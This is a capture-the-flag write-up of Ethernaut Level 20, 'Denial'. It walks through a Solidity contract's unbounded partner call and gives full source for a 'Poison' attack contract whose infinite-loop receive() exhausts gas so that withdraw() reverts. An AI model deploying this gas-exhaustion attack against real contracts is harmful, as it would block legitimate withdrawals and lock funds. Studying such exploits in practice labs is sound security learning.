# Ethernaut Level 20 — Denial

## Introduction

**Denial** is Level 20 of OpenZeppelin's Ethernaut Web3 CTF.

The objective is to prevent the `Denial` contract from completing its withdrawal process.

The contract sends part of its balance to a withdrawal partner before transferring another part to the owner. The important detail is that the partner is called using a low-level `call`, and the amount of gas used by that call is not restricted.

I used this behaviour to make the partner consume the gas forwarded to it, leaving the `Denial` contract without enough gas to finish the withdrawal.

---

## Objective

The objective is to make the `Denial` contract unable to complete `withdraw()`.

The contract allows anyone to set the withdrawal partner:

```solidity
function setWithdrawPartner(address _partner) public {
    partner = _partner;
}
```

The withdrawal function then sends a portion of the contract's balance to that partner and transfers another portion to the owner.

My attack contract becomes the withdrawal partner and uses its `receive()` function to consume the gas forwarded by the `Denial` contract.

---

## 1. Going Through the Denial Contract

I first went through the source code provided by Ethernaut.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

contract Denial {
    address public partner;
    address public constant owner = address(0xA9E);
    uint256 timeLastWithdrawn;
    mapping(address => uint256) withdrawPartnerBalances;

    function setWithdrawPartner(address _partner) public {
        partner = _partner;
    }

    function withdraw() public {
        uint256 amountToSend = address(this).balance / 100;

        partner.call{value: amountToSend}("");
        payable(owner).transfer(amountToSend);

        timeLastWithdrawn = block.timestamp;
        withdrawPartnerBalances[partner] += amountToSend;
    }

    receive() external payable {}

    function contractBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
```

### Understanding the state variables

```solidity
address public partner;
address public constant owner = address(0xA9E);
uint256 timeLastWithdrawn;
mapping(address => uint256) withdrawPartnerBalances;
```

- `partner` stores the address that receives a share during withdrawal.
- `owner` is a constant address that receives another share.
- `timeLastWithdrawn` stores the timestamp of the most recent successful withdrawal.
- `withdrawPartnerBalances` tracks the amount credited to each withdrawal partner.

### Understanding setWithdrawPartner()

```solidity
function setWithdrawPartner(address _partner) public {
    partner = _partner;
}
```

This function updates the withdrawal partner.

There is no access restriction on this function, so any account can change the partner address.

This means I can set my own attack contract as the partner.

### Understanding withdraw()

```solidity
function withdraw() public {
    uint256 amountToSend = address(this).balance / 100;

    partner.call{value: amountToSend}("");
    payable(owner).transfer(amountToSend);

    timeLastWithdrawn = block.timestamp;
    withdrawPartnerBalances[partner] += amountToSend;
}
```

The function first calculates one percent of the contract's current Ether balance:

```solidity
uint256 amountToSend = address(this).balance / 100;
```

It then sends that amount to the withdrawal partner:

```solidity
partner.call{value: amountToSend}("");
```

This is a low-level external call. Since the destination is a contract, its `receive()` function can execute when it receives the Ether.

The next line transfers the same amount to the owner:

```solidity
payable(owner).transfer(amountToSend);
```

Finally, the function updates the withdrawal timestamp and the partner's recorded balance.

The important detail is that the call to `partner` forwards almost all the gas available to the current call, subject to the EVM's gas-forwarding rules. The function does not specify a gas limit for this call.

It also does not check the returned success value.

This gives the partner control over how much of the available gas is consumed during its execution.

---

## 2. Finding the Exploit

I needed to make the partner use so much gas that the `Denial` contract could not continue executing `withdraw()`.

The call flow would be:

```text
My Wallet
    |
    v
Poison.attack()
    |
    +----> Denial.setWithdrawPartner(Poison)
    |
    v
Denial.withdraw()
    |
    v
Poison.receive()
    |
    v
Consumes forwarded gas
```

When `Denial` sends Ether to my attack contract, the attack contract's `receive()` function executes.

If that function keeps running without finishing, it consumes the gas forwarded by `Denial`.

Even though the low-level call can return `false` when the recipient runs out of gas, the `Denial` contract still has to execute the remaining instructions, including the transfer to the owner.

By consuming most of the available gas in the partner call, I can leave insufficient gas for the rest of `withdraw()` to complete.

---

## 3. Creating the Attack Contract

I created a contract called `Poison`.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

contract Poison {
    Denial denial;

    constructor(address payable _target) {
        denial = Denial(_target);
    }

    function attack() public {
        denial.setWithdrawPartner(address(this));
        denial.withdraw();
    }

    receive() external payable {
        while (true) {
            // Consume gas
        }
    }
}
```

### Connecting to the Denial contract

```solidity
Denial denial;
```

I declared a state variable of type `Denial` to hold a reference to the target contract.

```solidity
constructor(address payable _target) {
    denial = Denial(_target);
}
```

The constructor accepts the address of the Ethernaut Denial instance.

When deploying `Poison`, I pass the target Denial contract address. The address is cast to the `Denial` contract type and stored in `denial`.

This allows the attack contract to call the target's functions.

### Implementing attack()

```solidity
function attack() public {
    denial.setWithdrawPartner(address(this));
    denial.withdraw();
}
```

The attack function performs two operations.

First, it sets the Poison contract as the withdrawal partner:

```solidity
denial.setWithdrawPartner(address(this));
```

Here, `address(this)` is the address of the currently executing Poison contract.

Next, it calls the target's withdrawal function:

```solidity
denial.withdraw();
```

The Denial contract now sends Ether to Poison as its withdrawal partner.

### Implementing receive()

```solidity
receive() external payable {
    while (true) {
        // Consume gas
    }
}
```

This is the part that prevents the withdrawal from completing.

The `receive()` function is executed when the Poison contract receives Ether without calldata.

The `while (true)` loop never reaches a stopping condition. It keeps executing until the gas forwarded to this call is exhausted.

As a result, the partner call cannot complete successfully.

The Denial contract is then left with only the gas that was not forwarded to the partner call. If that remaining gas is insufficient to execute the owner transfer and the remaining state updates, the entire `withdraw()` transaction reverts.

---

## 4. Executing the Attack

After deploying the Poison contract with the Ethernaut Denial instance address, I call:

```solidity
attack()
```

The attack function first sets Poison as the withdrawal partner and then calls `withdraw()`.

The execution proceeds as follows:

### Step 1: Set the withdrawal partner

```solidity
denial.setWithdrawPartner(address(this));
```

The `partner` variable in Denial is now the address of Poison.

### Step 2: Start the withdrawal

```solidity
denial.withdraw();
```

Denial calculates the amount to send and calls the partner:

```solidity
partner.call{value: amountToSend}("");
```

### Step 3: Execute Poison's receive()

Since Poison is the partner, its `receive()` function is triggered.

```solidity
receive() external payable {
    while (true) {
        // Consume gas
    }
}
```

The infinite loop consumes the gas forwarded to the external call.

### Step 4: Prevent the withdrawal from completing

The partner call runs out of gas and fails. The low-level `call` itself does not automatically revert the caller because its return value is not checked.

However, the Denial contract still needs enough gas to execute:

```solidity
payable(owner).transfer(amountToSend);
```

and the remaining state updates.

The gas consumed by Poison leaves insufficient gas for the withdrawal to finish, causing the transaction to revert.

---

## 5. Verifying the Denial

The important check is that `withdraw()` cannot complete successfully after Poison has been set as the withdrawal partner.

The attack does not need to steal the Ether or change the owner. It prevents the withdrawal process from completing by exhausting the gas available to it.

## Level 20 — Completed ✅
